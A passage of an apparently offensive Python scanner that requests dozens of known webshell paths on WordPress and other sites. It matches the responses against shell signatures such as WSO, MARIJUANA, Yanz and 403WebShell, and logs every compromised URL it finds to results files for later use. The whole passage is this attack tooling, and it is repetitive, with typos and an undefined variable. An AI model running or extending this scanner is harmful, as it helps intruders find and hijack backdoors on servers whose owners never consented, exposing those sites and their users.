            open('results/mailer.txt', 'a').write(url_http + '/leafmailer.php\n')

        check = requests.get(url_http + '/wp-conetnt/leaf.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Leaf PHPMailer' in check.text:
            succesmailer(url_http)
            open('results/mailer.txt', 'a').write(url_http + '/wp-conetnt/leaf.php\n')
                    
    except Exception as e:
        failed(url_http)

def shells(tujuan):
    try:
        url_http = 'http://' + code_shell.url_domain(tujuan)
        
        check = requests.get(url_http + '/alfa-rex.php', headers=headers, allow_redirects=True, timeout=15)
        if '<b>Yanz Webshell!</b>' in check.content:
            succeswso(url_http)
            open('results/Yanz Webshell!.txt', 'a').write(url_http + '/alfa-rex.php\n')

        check = requests.get(url_http + '/.well-known/pki-validation/cloud.php', headers=headers, allow_redirects=True, verify=False, timeout=15)
        if 'Shell Bypass 403 GE-C666C' in check.content:
            succesbad(url_http)
            open('results/bad.txt', 'a').write(url_http + '/.well-known/pki-validation/cloud.php\n')

        check = requests.get(url_http + '/wp-content/themes/applica/400.php', headers=headers, allow_redirects=True, timeout=15)
        if '#wp_config_error#' in check.content:
            succesbad(url_http)
            open('results/bad.txt', 'a').write(url_http + '/wp-content/themes/applica/400.php\n')

        check = requests.get(url_http + '/repeater.php', headers=headers, allow_redirects=True, timeout=15)
        if '<b>Yanz Webshell!</b>' in check.content:
            succeswso(url_http)
            open('results/Yanz Webshell!.txt', 'a').write(url_http + '/repeater.php\n')

        check = requests.get(url_http + '/wp-admin/js/widgets/about.php7', headers=headers, allow_redirects=True, timeout=15)
        if '<b>Yanz Webshell!</b>' in check.content:
            succeswso(url_http)
            open('results/Yanz Webshell!.txt', 'a').write(url_http + '/wp-admin/js/widgets/about.php7\n')

        check = requests.get(url_http + '/alfa-rex.php7', headers=headers, allow_redirects=True, timeout=15)
        if '<b>Yanz Webshell!</b>' in check.content:
            succeswso(url_http)
            open('results/Yanz Webshell!.txt', 'a').write(url_http + '/alfa-rex.php7\n')

        check = requests.get(url_http + '/wp-includes/theme-compat/wp-conflg.php', headers=headers, allow_redirects=True, verify=False, timeout=15)
        if '@Ghazascanner_2019runbot' in check.content:
            succesbad(url_http)
            open('results/bad.txt', 'a').write(url_http + '/wp-includes/theme-compat/wp-conflg.php\n')

        check = requests.get(url_http + '/wp-admin/js/about.php', headers=headers, allow_redirects=True, verify=False, timeout=15)
        if '<b>Yanz Webshell!</b>' in check.text or "Upload file: </span>" in check.text or "Uname:" in check.text:
            succeswso(url_http)
            open('results/Yanz Webshell!.txt', 'a').write(url_http + '/wp-admin/js/about.php\n')

        check = requests.get(url_http + '/ioxi-rex4.php7', headers=headers, allow_redirects=True, verify=False, timeout=15)
        if '<b>Yanz Webshell!</b>' in check.text or "Upload file: </span>" in check.text or "Uname:" in check.text:
            succeswso(url_http)
            open('results/Yanz Webshell!.txt', 'a').write(url_http + '/ioxi-rex4.php7\n')
            
        check = requests.get(url_http + '/wp-content/plugins/seoo/alfa-ioxi.php', headers=headers, allow_redirects=True, verify=False, timeout=15)
        if '<b>Yanz Webshell!</b>' in check.text or "Upload file: </span>" in check.text or "Uname:" in check.text:
            succeswso(url_http)
            open('results/Yanz Webshell!.txt', 'a').write(url_http + '/wp-content/plugins/seoo/alfa-ioxi.php\n')

        check = requests.get(url_http + '/wp-includes/php-compat/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-includes/php-compat/themes.php\n')

        check = requests.get(url_http + '/wp-admin/user/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-admin/user/themes.php\n')

        check = requests.get(url_http + '/wp-includes/SimplePie/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-includes/SimplePie/themes.php\n')

        check = requests.get(url_http + '/wp-includes/block-patterns/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-includes/block-patterns/themes.php\n')

        check = requests.get(url_http + '/wp-includes.bak/block-patterns/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-includes.bak/block-patterns/themes.php\n')

        check = requests.get(url_http + '/wp-includes/customize/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-includes/customize/themes.php\n')

        check = requests.get(url_http + '/wp-includes/IXR/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-includes/IXR/themes.php\n')

        check = requests.get(url_http + '/.wp-cli/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/.wp-cli/themes.php\n')

        check = requests.get(url_http + '/wp-content/languages/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-content/languages/themes.php\n')

        check = requests.get(url_http + '/wp-admin.bak/dir/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-admin.bak/dir/themes.php\n')
        
        else:
            print(' -| {:<50} --> {}[Failed]'.format(url, fr))
    except:
        pass
        
def checkthemes(url):
    try:
        url_http = 'http://' + code_shell.url_domain(url)

        check = requests.get(url_http + '/wp-includes/block-supports/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-includes/block-supports/themes.php\n')

        check = requests.get(url_http + '/wp-admin/images/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-admin/images/themes.php\n')

        check = requests.get(url_http + '/wp-includes/js/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-includes/js/themes.php\n')

        check = requests.get(url_http + '/wp-includes/pomo/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-includes/pomo/themes.php\n')

        check = requests.get(url_http + '/wp-content/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-content/themes.php\n')

        check = requests.get(url_http + '/wp-includes/css/themes.php ', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-includes/css/themes.php\n')

        check = requests.get(url_http + '/wp-admin/js/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-admin/js/themes.php\n')

        check = requests.get(url_http + '/wp-includes/rest-api/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-includes/rest-api/themes.php\n')

        check = requests.get(url_http + '/wp-admin/maint/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-admin/maint/themes.php\n')

        check = requests.get(url_http + '/wp-includes/Requests/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-includes/Requests/themes.php\n')

        check = requests.get(url_http + '/wp-content/fonts/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-content/fonts/themes.php\n')

        check = requests.get(url_http + '/wp-content/themes/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-content/themes/themes.php\n')

        check = requests.get(url_http + '/wp-includes/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-includes/themes.php\n')

        check = requests.get(url_http + '/wp-content/backups-dup-lite/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-content/backups-dup-lite/themes.php\n')

        check = requests.get(url_http + '/wp-content/uploads/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-content/uploads/themes.php\n')

        check = requests.get(url_http + '/wp-includes/theme-compat/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-includes/theme-compat/themes.php\n')

        check = requests.get(url_http + '/wp-content/updraft/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-content/updraft/themes.php\n')

        check = requests.get(url_http + '/css/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/css/themes.php\n')

        check = requests.get(url_http + '/wp-admin/includes/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-admin/includes/themes.php\n')

        check = requests.get(url_http + '/wp-includes/certificates/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or 'drwxr-xr-x' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp-includes/certificates/themes.php\n')
                         
    except Exception as e:
        failed(url_http)
        
def lastgbac(url):
    try:
        url_http = 'http://' + code_shell.url_domain(url)

        check = requests.get(url_http + '/wp-content/plugins/yyobang/mar.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text:
            succesmar(url_http)
            open('results/MARIJUANA.txt', 'a').write(url_http + '/wp-content/plugins/yyobang/mar.php\n')
        else:
            failed(url_http)

        check = requests.get(url_http + '/wp-content/plugins/press/wp-class.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'WSO 4.2.5' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-content/plugins/press/wp-class.php\n')

        check = requests.get(url_http + '/wp-includes/Requests/Text/admin.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Shell Bypass 403 GE-C666C' in check.text:
            succesbad(url_http)
            open('results/bad.txt', 'a').write(url_http + '/wp-includes/Requests/Text/admin.php\n')

        check = requests.get(url_http + '/fm1.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/fm1.php\n')

        check = requests.get(url_http + '/wp-content/themes/finley/min.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Yanz Webshell!' in check.text:
            succesyanz(url_http)
            open('results/Yanz Webshell!.txt', 'a').write(url_http + '/wp-content/themes/finley/min.php\n')

        check = requests.get(url_http + '/wp-head.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Yanz Webshell!' in check.text:
            succesyanz(url_http)
            open('results/Yanz Webshell!.txt', 'a').write(url_http + '/wp-head.php\n')

        check = requests.get(url_http + '/.well-known/index.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text:
            succesmar(url_http)
            open('results/MARIJUANA.txt', 'a').write(url_http + '/.well-known/index.php\n')
            
        check = requests.get(url_http + '/goods.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/goods.php\n')

        check = requests.get(url_http + '/function/function.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/function/function.php\n')

        check = requests.get(url_http + '/index/function.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/index/function.php\n')
            
        check = requests.get(url_http + '/users.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '<b>Yanz Webshell!</b>' in check.text or "Upload file: </span>" in check.text or "Uname:" in check.text or '<title>||TINY SHELL ||</title>' in check.text or '<title>Uploader Sp3Ctra</title>' in check.text or '-rw-r--r--' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/users.php\n')

        check = requests.get(url_http + '/classwithtostring.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '<b>Yanz Webshell!</b>' in check.text or "Upload file: </span>" in check.text or "Uname:" in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/classwithtostring.php\n')

        check = requests.get(url_http + '/alfanew.PHP7', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '<b>Yanz Webshell!</b>' in check.text or "Upload file: </span>" in check.text or "Uname:" in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/alfanew.PHP7\n')

        check = requests.get(url_http + '/ms.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'MS Shell' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/ms.php\n')

        check = requests.get(url_http + '/msl.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'MS Shell' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/msl.php\n')
            
        check = requests.get(url_http + '/plugin.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '{Ninja-Shell}' in check.text:
            succesninja(url_http)
            open('results/Ninja-shells.txt', 'a').write(url_http + '/plugin.php\n')

        check = requests.get(url_http + '/wp-configs.php?p=', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '<!--%PDF-yt-->' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/wp-configs.php?p=\n')

        check = requests.get(url_http + '/content.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '%PDF' in check.text or '403WebShell' in check.text or 'Uname:' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/content.php\n')

        check = requests.get(url_http + '/obfs.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '%PDF' in check.text or '403WebShell' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/obfs.php\n')
              
    except Exception as e:
        failed(url_http)

def lastgbac1(url):
    try:
        url_http = 'http://' + code_shell.url_domain(url)

        check = requests.get(url_http + '/options-reading.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/options-reading.php\n')
 
        check = requests.get(url_http + '/ms-sites.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/ms-sites.php\n')
           
        check = requests.get(url_http + '/edit-form-advanced.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/edit-form-advanced.php\n')
            
        check = requests.get(url_http + '/wp-includes/js/tinymce/skins/lightgray/img/index.php?p=', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Tiny File Manager' in check.text:
            succestiny(url_http)
            open('results/tiny.txt', 'a').write(url_http + '/wp-includes/js/tinymce/skins/lightgray/img/index.php?p=\n')

        check = requests.get(url_http + '/admin.php?p=', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'File Manager </a>' in check.text or '{Ninja-Shell}' in check.text or 'File Upload :' in check.text or 'Gel4y' in check.text or 'Upload File :' in check.text:
            succestiny(url_http)
            open('results/tiny.txt', 'a').write(url_http + '/admin.php\n')
            
        check = requests.get(url_http + '/radio.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'BlackDragon' in check.text or "drwxr-xr-x" in check.text:
            print(' -| {:<50} --> {}[Succesfully] [radio]'.format(url_http, fg))
            open('results/radio.txt', 'a').write(url_http + '/radio.php\n')
 
        check = requests.get(url_http + '/themes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '<title>403WebShell</title>' in check.text or "drwxr-xr-x" in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/themes.php\n')
                            
        check = requests.get(url_http + '/wp-content/plugins/w0rdpr3ssnew/about.phpp', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Faizzz-Chin ShellXploit' in check.text:
            succesbad(url_http)
            open('results/bad.txt', 'a').write(url_http + '/wp-content/plugins/w0rdpr3ssnew/about.phpp\n')

        check = requests.get(url_http + '/wp-content/plugins/w0rdpr3ssnew/wp-login.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Public Shell Version 2.0' in check.text:
            succesbad(url_http)
            open('results/bad.txt', 'a').write(url_http + '/wp-content/plugins/w0rdpr3ssnew/wp-login.php\n')
            
        check = requests.get(url_http + '/wp-content/plugins/ioptimization/IOptimize.php?rchk', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'type="file"><input type="submit" value="Upload"' in check.text:
            succesbad(url_http)
            open('results/bad.txt', 'a').write(url_http + '/wp-content/plugins/ioptimization/IOptimize.php?rchk\n')
            
        check = requests.get(url_http + '/wp-content/themes/seotheme/db.php?u', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'input name="_upl" type="submit" id="_upl" value="Upload"' in check.text:
            succesbad(url_http)
            open('results/bad.txt', 'a').write(url_http + '/wp-content/themes/seotheme/db.php?u\n')
               
        check = requests.get(url_http+'/index.php?3x=3x', headers=code_shell.headers, verify=False, timeout=15)
        if "<title>Upload files...</title>" in check.content:
            succesbad(url_http)
            open('results/bad.txt', 'a').write(url_http + '/index.php?3x=3x\n')
                
        check = requests.get(url_http+"/wp-content/plugins/TOPXOH/wDR.php", headers=code_shell.headers, verify=False, timeout=15)
        if "FilesMan" in check.content:
            succesbad(url_http)
            open('results/bad.txt', 'a').write(url_http + '/wp-content/plugins/TOPXOH/wDR.php\n')
                
        check = requests.get(url_http + '/.well-known/index.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'input type="text" readonly="1" id="upload_visible"' in check.text:
            succesbad(url_http)
            open('results/bad.txt', 'a').write(url_http + '/.well-known/index.php\n')
              
    except Exception as e:
        failed(url_http)
        
def marijuana(url):
    try:
        site = 'http://' + code_shell.url_domain(url)
        check = requests.get(site+'/wp-content/plugins/seoplugins/mar.php',headers=code_shell.headers, allow_redirects=True,timeout=15)
        if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                succesmar(site)
                open('results/MARIJUANA.txt', 'a').write(site + '/wp-content/plugins/seoplugins/mar.php\n')
        else:
            site = 'http://' + code_shell.url_domain(url)
            check = requests.get(site+'/wp-content/plugins/seoplugins/mar.php',headers=code_shell.headers, allow_redirects=True,verify=False ,timeout=15)
            if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                    succesmar(site)
                    open('results/MARIJUANA.txt', 'a').write(site + '/wp-content/plugins/seoplugins/mar.php\n')
            else:
                pass
                site = 'http://' + code_shell.url_domain(url)
        check = requests.get(site+'/wp-content/themes/seotheme/mar.php',headers=code_shell.headers, allow_redirects=True,timeout=15)
        if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                succesmar(site)
                open('results/MARIJUANA.txt', 'a').write(site + '/wp-content/themes/seotheme/mar.php\n')
        else:
            site = 'http://' + code_shell.url_domain(url)
            check = requests.get(site+'/wp-content/themes/seotheme/mar.php',headers=code_shell.headers, allow_redirects=True,verify=False ,timeout=15)
            if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                    succesmar(site)
                    open('results/MARIJUANA.txt', 'a').write(site + '/wp-content/themes/seotheme/mar.php\n')
            else:
                pass
                site = 'http://' + code_shell.url_domain(url)
        check = requests.get(site+'/images/mar.php',headers=code_shell.headers, allow_redirects=True,timeout=15)
        if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                succesmar(site)
                open('results/MARIJUANA.txt', 'a').write(site + '/images/mar.php\n')
        else:
            site = 'http://' + code_shell.url_domain(url)
            check = requests.get(site+'/images/mar.php',headers=code_shell.headers, allow_redirects=True,verify=False ,timeout=15)
            if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                    succesmar(site)
                    open('results/MARIJUANA.txt', 'a').write(site + '/images/mar.php\n')
            else:
                pass
                site = 'http://' + code_shell.url_domain(url)
        check = requests.get(site+'/m4r1ju4n4.php',headers=code_shell.headers, allow_redirects=True,timeout=15)
        if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                succesmar(site)
                open('results/MARIJUANA.txt', 'a').write(site + '/m4r1ju4n4.php\n')
        else:
            site = 'https://' + code_shell.url_domain(url)
            check = requests.get(site+'/m4r1ju4n4.php',headers=code_shell.headers, allow_redirects=True,verify=False ,timeout=15)
            if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                    succesmar(site)
                    open('results/MARIJUANA.txt', 'a').write(site + '/m4r1ju4n4.php\n')
            else:
               pass           
        site = 'http://' + code_shell.url_domain(url)
        check = requests.get(site+'/marijuana.php',headers=code_shell.headers, allow_redirects=True,timeout=15)
        if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                succesmar(site)
                open('results/MARIJUANA.txt', 'a').write(site + '/marijuana.php\n')
        else:
            site = 'https://' + code_shell.url_domain(url)
            check = requests.get(site+'/marijuana.php',headers=code_shell.headers, allow_redirects=True,verify=False ,timeout=15)
            if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                    succesmar(site)
                    open('results/MARIJUANA.txt', 'a').write(site + '/marijuana.php\n')
            else:
                pass
                site = 'http://' + code_shell.url_domain(url)
        check = requests.get(site+'/wp-admin/css/colors/coffee/mari.php',headers=code_shell.headers, allow_redirects=True,timeout=15)
        if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                succesmar(site)
                open('results/MARIJUANA.txt', 'a').write(site + '/wp-admin/css/colors/coffee/mari.php\n')
        else:
            site = 'https://' + code_shell.url_domain(url)
            check = requests.get(site+'/wp-admin/css/colors/coffee/mari.php',headers=code_shell.headers, allow_redirects=True,verify=False ,timeout=15)
            if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                    succesmar(site)
                    open('results/MARIJUANA.txt', 'a').write(site + '/wp-admin/css/colors/coffee/mari.php\n')
            else:
                pass
                site = 'http://' + code_shell.url_domain(url)
        check = requests.get(site+'/wp-admin/css/colors/coffee/marijuana.php',headers=code_shell.headers, allow_redirects=True,timeout=15)
        if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                succesmar(site)
                open('results/MARIJUANA.txt', 'a').write(site + '/wp-admin/css/colors/coffee/marijuana.php\n')
        else:
            site = 'https://' + code_shell.url_domain(url)
            check = requests.get(site+'/wp-admin/css/colors/coffee/marijuana.php',headers=code_shell.headers, allow_redirects=True,verify=False ,timeout=15)
            if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                    succesmar(site)
                    open('results/MARIJUANA.txt', 'a').write(site + '/wp-admin/css/colors/coffee/marijuana.php\n')
            else:
                pass
                site = 'http://' + code_shell.url_domain(url)
        check = requests.get(site+'/wp-admin/css/colors/maro.php',headers=code_shell.headers, allow_redirects=True,timeout=15)
        if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                succesmar(site)
